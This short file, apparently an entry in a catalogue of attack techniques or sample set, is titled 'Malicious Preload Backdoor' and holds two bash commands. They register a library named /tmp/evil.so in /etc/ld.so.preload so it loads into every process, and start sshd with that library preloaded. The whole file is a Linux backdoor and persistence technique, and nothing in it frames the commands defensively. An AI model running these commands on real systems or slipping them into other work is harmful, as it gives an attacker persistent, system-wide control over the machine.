---
name: Malicious Preload Backdoor
---
```bash
echo /tmp/evil.so > /etc/ld.so.preload
LD_PRELOAD=/tmp/evil.so /usr/bin/sshd
```
